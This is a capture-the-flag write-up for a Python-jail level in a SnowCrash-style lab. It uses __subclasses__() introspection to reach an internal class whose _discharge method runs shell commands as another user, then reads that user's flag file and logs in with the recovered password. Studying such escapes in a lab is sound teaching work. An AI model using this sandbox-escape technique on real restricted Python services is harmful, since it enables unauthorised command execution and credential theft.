# Level07 - jail :

## 🔍 1. Looking for clues

Logging in as `level07` drops us into a restricted interactive session (`Session validator v2.1.4`) where standard shell navigation fails and inputs are evaluated as Python expressions (`len('abc')` returns `3`).

```bash
Session validator v2.1.4 — restricted access
You will never escape this
level07@snowcrash:~$ cd ..
Validator: invalid syntax (<session>, line 1)
level07@snowcrash:~$ ls
README
level07@snowcrash:~$ ls /etc/
Validator: ls: cannot access '/etc/': No such file or directory
level07@snowcrash:~$ len('abc')
3
```

Confirming our current identity (`uid=2007(level07)`) and running process (`jail.py`) shows that the session itself is driven by `jail.py` rather than a standard shell:

```bash
level07@snowcrash:~$ id
uid=2007(level07) gid=2007(level07) groups=2007(level07)
level07@snowcrash:~$ env
SHELL=/opt/snowcrash/level07/jail.py
level07@snowcrash:~$ ps aux
  PID TTY          TIME CMD
 2007 pts/0    00:00:00 jail.py
```

Using dynamic introspection (`().__class__.__bases__[0].__subclasses__()`) to probe the runtime environment, we locate classes belonging to `prisonlib` and map only the path needed for exploitation:

```bash
level07@snowcrash:~$ [c.__name__ for c in ().__class__.__bases__[0].__subclasses__() if getattr(c, '__module__', None) == 'prisonlib']
['_NodeBase', '_RegistryMixin']
```

```Plaintext
prisonlib (module)
│
└── _NodeBase  (attribute: _node_id)
      ├── _CoreBase  (attribute: _node_id)
      │    └── _SessionBase  (attributes: _node_id, _SESSIONS, _MAX_SESSIONS)
      │         └── Validator  (MRO: Validator -> _SessionBase -> _CoreBase -> _NodeBase -> object)
      │                ├── Attributes : _node_id, VERSION, BUILD, _wire (after __init__)
      │                └── Methods    : __init__, process, reset, check, validate, execute, submit, status, error
      │
      └── _WireBase  (attributes: _node_id, _MAX_FRAME)
           └── _PipeWire  (attributes: _node_id, _open)
                 └── Methods    : __init__, read, write, send, _discharge, close, checkpoint
```

## 🔬 2. Analysis

Here the interesting capabilities sit inside `prisonlib` classes (`Validator` and `_PipeWire`).

Probing `Validator` directly without initialization fails because instance attributes such as `_wire` are created during `__init__`. Once `v.__init__(v)` is called on the class object:

- `v._wire` is initialized as an active `_PipeWire` instance (`{'_open': True}`).

- `_PipeWire._discharge(self, payload)` takes a command string (`payload`) and runs it with **flag07** privileges (`uid=2007(flag07)`).

Since Python expressions are evaluated directly in the `jail.py` session, we can trigger that initialization and call `_discharge(...)` in a single expression under **flag07**.

## 🛠️ 3. Resolution

First, we initialize `Validator`, call `_discharge` to inspect `/home/flag07` and confirm `uid=2007(flag07)`:

```bash
level07@snowcrash:~$ [v := [c for c in ().__class__.__bases__[0].__subclasses__() if c.__name__ == '_NodeBase'][0].__subclasses__()[0].__subclasses__()[1].__subclasses__()[0], v.__init__(v), v._wire._discharge('ls -la /home/flag07; id')][2]
total 24
drwxr-x---  2 flag07 flag07 4096 Jun  9  2026 .
drwxr-xr-x 37 root   root   4096 Jun  9  2026 ..
-rw-r--r--  1 flag07 flag07  220 Mar 31  2024 .bash_logout
-rw-r--r--  1 flag07 flag07 3771 Mar 31  2024 .bashrc
-r--------  1 flag07 flag07   26 Jun  9  2026 .flag
-rw-r--r--  1 flag07 flag07  807 Mar 31  2024 .profile
uid=2007(flag07) gid=1010(level07) groups=1010(level07),1001(levelgroup)
```

Then we read the flag through `_discharge`:

```bash
level07@snowcrash:~$ [v := [c for c in ().__class__.__bases__[0].__subclasses__() if c.__name__ == '_NodeBase'][0].__subclasses__()[0].__subclasses__()[1].__subclasses__()[0], v.__init__(v), v._wire._discharge('cat /home/flag07/.flag')][2]
fiumuikeil8rung8ahcuiperb
```

## 🔑 4. Validation

```bash
$ su level08
Password: fiumuikeil8rung8ahcuiperb
level08@snowcrash:~$
```

**Flag / Password :** `fiumuikeil8rung8ahcuiperb`

### 💡 Key Takeaway:
- In a restricted Python session that evaluates expressions in-process, `__subclasses__()` lets you locate internal classes dynamically, initialize uninstantiated objects via `__init__`, and call privileged methods such as `_PipeWire._discharge(...)` directly